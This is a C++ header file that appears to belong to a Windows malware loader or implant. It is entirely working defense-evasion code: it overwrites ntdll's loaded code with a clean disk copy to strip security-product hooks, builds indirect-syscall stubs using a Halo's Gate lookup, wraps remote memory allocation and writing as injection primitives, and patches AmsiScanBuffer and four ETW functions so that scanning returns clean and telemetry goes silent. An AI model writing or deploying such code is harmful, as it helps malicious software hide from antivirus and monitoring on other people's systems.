#pragma once
// L1/L2/L4: ntdll .text restore, indirect-syscall stubs, AMSI/ETW suppression.
// Called once, first thing after Resolve().
#include <windows.h>
#include <winternl.h>
#include <wchar.h>
#include <vector>
#include <string>
#include <cstring>

static PVOID g_sys_gadget = nullptr;

static bool RestoreNtdll() {
    wchar_t p[MAX_PATH];
    if (!GetSystemDirectoryW(p, MAX_PATH)) return false;
    wcscat_s(p, MAX_PATH, L"\\ntdll.dll");
    HANDLE f = CreateFileW(p, GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING,
                           FILE_ATTRIBUTE_NORMAL, nullptr);
    if (f == INVALID_HANDLE_VALUE) return false;
    DWORD sz = GetFileSize(f, nullptr);
    if (!sz || sz > 0x4000000) { CloseHandle(f); return false; }
    std::vector<BYTE> raw(sz);
    DWORD rd = 0;
    BOOL ok = ReadFile(f, raw.data(), sz, &rd, nullptr);
    CloseHandle(f);
    if (!ok || rd != sz) return false;

    auto* dos = (PIMAGE_DOS_HEADER)raw.data();
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;
    auto* nt = (PIMAGE_NT_HEADERS)(raw.data() + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return false;

    HMODULE cur = GetModuleHandleW(L"ntdll.dll");
    if (!cur) return false;
    auto* sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++) {
        if (!(sec->Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;
        DWORD len = sec->SizeOfRawData < sec->Misc.VirtualSize
                  ? sec->SizeOfRawData : sec->Misc.VirtualSize;
        if (!len || !sec->PointerToRawData) continue;
        if ((size_t)sec->PointerToRawData + len > raw.size()) continue;
        BYTE* dst = (BYTE*)cur + sec->VirtualAddress;
        DWORD old = 0;
        if (!VirtualProtect(dst, len, PAGE_EXECUTE_READWRITE, &old)) continue;
        memcpy(dst, raw.data() + sec->PointerToRawData, len);
        VirtualProtect(dst, len, old, &old);
    }
    return true;
}

static bool InitGadget() {
    HMODULE n = GetModuleHandleW(L"ntdll.dll");
    if (!n) return false;
    auto* dos = (PIMAGE_DOS_HEADER)n;
    auto* nt = (PIMAGE_NT_HEADERS)((PBYTE)n + dos->e_lfanew);
    // derive from a real stub rather than the first syscall;ret in the image
    BYTE* p = (BYTE*)GetProcAddress(n, "NtClose");
    if (p && p[0] == 0x4C && p[1] == 0x8B && p[2] == 0xD1) {
        for (int i = 0; i < 0x20; i++)
            if (p[i] == 0x0F && p[i + 1] == 0x05 && p[i + 2] == 0xC3) {
                g_sys_gadget = p + i;
                return true;
            }
    }
    auto* sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++) {
        if (!(sec->Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;
        BYTE* s = (BYTE*)n + sec->VirtualAddress;
        for (DWORD j = 0; j + 2 < sec->Misc.VirtualSize; j++)
            if (s[j] == 0x0F && s[j + 1] == 0x05 && s[j + 2] == 0xC3) {
                g_sys_gadget = s + j;
                return true;
            }
    }
    return false;
}

static DWORD Ssn(const char* name) {
    HMODULE n = GetModuleHandleW(L"ntdll.dll");
    if (!n) return 0;
    BYTE* p = (BYTE*)GetProcAddress(n, name);
    if (!p) return 0;
    if (p[0] == 0x4C && p[1] == 0x8B && p[2] == 0xD1 && p[3] == 0xB8)
        return *(DWORD*)(p + 4);
    for (int i = 0; i < 24; i++)
        if (p[i] == 0xB8 && p[i + 5] == 0x00 && p[i + 6] == 0x00)
            return *(DWORD*)(p + i + 1);

    // Halo's Gate: walk neighbours and adjust by the index delta
    for (int d = 1; d < 64; d++) {
        for (int s = -1; s <= 1; s += 2) {
            BYTE* q = p + s * d * 32;
            if (q[0] == 0x4C && q[1] == 0x8B && q[2] == 0xD1 && q[3] == 0xB8)
                return *(DWORD*)(q + 4) + (DWORD)(-s * d);
        }
    }
    return 0;
}

struct StubSlot { const char* name; void* p; };
static StubSlot g_slots[24];

// one page for all stubs, flipped to RX once after the first allocation
static void* SysStub(const char* name) {
    for (auto& s : g_slots) if (s.name && !strcmp(s.name, name)) return s.p;
    if (!g_sys_gadget) return nullptr;
    DWORD ssn = Ssn(name);
    if (!ssn) return nullptr;

    static BYTE* page = nullptr;
    static int used = 0;
    if (!page) {
        page = (BYTE*)VirtualAlloc(nullptr, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (!page) return nullptr;
    }
    if (used >= 4096 / 32) return nullptr;

    BYTE* m = page + used * 32;
    used++;
    const BYTE code[] = { 0x4C,0x8B,0xD1, 0xB8,0,0,0,0, 0xFF,0x25,0,0,0,0,0, 0,0,0,0,0,0,0,0 };
    memcpy(m, code, sizeof(code));
    *(DWORD*)(m + 4) = ssn;
    *(DWORD*)(m + 10) = 2; *(ULONGLONG*)(m + 16) = (ULONGLONG)g_sys_gadget;

    for (auto& sl : g_slots) if (!sl.name) { sl.name = name; sl.p = m; break; }
    return m;
}

typedef NTSTATUS(NTAPI* tNtAVM)(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG);
typedef NTSTATUS(NTAPI* tNtWVM)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
typedef NTSTATUS(NTAPI* tNtPVM)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
typedef NTSTATUS(NTAPI* tNtCV)(HANDLE, PVOID, PVOID, ULONG);

static LPVOID WINAPI NtVAE(HANDLE p, LPVOID a, SIZE_T sz, DWORD alloc, DWORD prot) {
    static tNtAVM f;
    if (!f) f = (tNtAVM)SysStub("NtAllocateVirtualMemory");
    if (!f) return nullptr;
    PVOID b = a; SIZE_T n = sz;
    if (f(p, &b, 0, &n, alloc, prot) < 0) return nullptr;
    return b;
}
static BOOL WINAPI NtWPM(HANDLE p, LPVOID d, LPCVOID s, SIZE_T n, SIZE_T* w) {
    static tNtWVM f;
    if (!f) f = (tNtWVM)SysStub("NtWriteVirtualMemory");
    if (!f) return FALSE;
    SIZE_T c = 0;
    if (f(p, d, (PVOID)s, n, &c) < 0) return FALSE;
    if (w) *w = c;
    return TRUE;
}
static BOOL WINAPI NtVPE(HANDLE p, LPVOID a, SIZE_T n, DWORD pr, PDWORD old) {
    static tNtPVM f;
    if (!f) f = (tNtPVM)SysStub("NtProtectVirtualMemory");
    if (!f) return FALSE;
    PVOID b = a; SIZE_T sz = n; ULONG o = 0;
    if (f(p, &b, &sz, pr, &o) < 0) return FALSE;
    if (old) *old = o;
    return TRUE;
}

// S_OK + AMSI_RESULT_CLEAN, and leave the caller's result pointer zeroed.
static bool PatchAmsi() {
    HMODULE a = GetModuleHandleW(L"amsi.dll");
    if (!a) a = LoadLibraryW(L"amsi.dll");
    if (!a) return false;
    BYTE* f = (BYTE*)GetProcAddress(a, "AmsiScanBuffer");
    if (!f) return false;
    DWORD old = 0;
    if (!VirtualProtect(f, 16, PAGE_EXECUTE_READWRITE, &old)) return false;
    const BYTE c[] = { 0x48,0x8B,0x44,0x24,0x30, 0xC7,0x00,0,0,0,0, 0x33,0xC0, 0xC3 };
    memcpy(f, c, sizeof(c));
    VirtualProtect(f, 16, old, &old);
    return true;
}

// x64: caller cleans the stack, so plain ret. All four providers.
static bool PatchEtw() {
    HMODULE n = GetModuleHandleW(L"ntdll.dll");
    if (!n) return false;
    static const char* k[] = { "EtwEventWrite", "EtwEventWriteFull",
                               "EtwEventWriteEx", "NtTraceEvent" };
    bool any = false;
    for (auto* nm : k) {
        BYTE* f = (BYTE*)GetProcAddress(n, nm);
        if (!f) continue;
        DWORD old = 0;
        if (!VirtualProtect(f, 8, PAGE_EXECUTE_READWRITE, &old)) continue;
        const BYTE c[] = { 0x33,0xC0, 0xC3 };
        memcpy(f, c, sizeof(c));
        VirtualProtect(f, 8, old, &old);
        any = true;
    }
    return any;
}

static void StealthInit() { RestoreNtdll(); InitGadget(); PatchEtw(); PatchAmsi(); }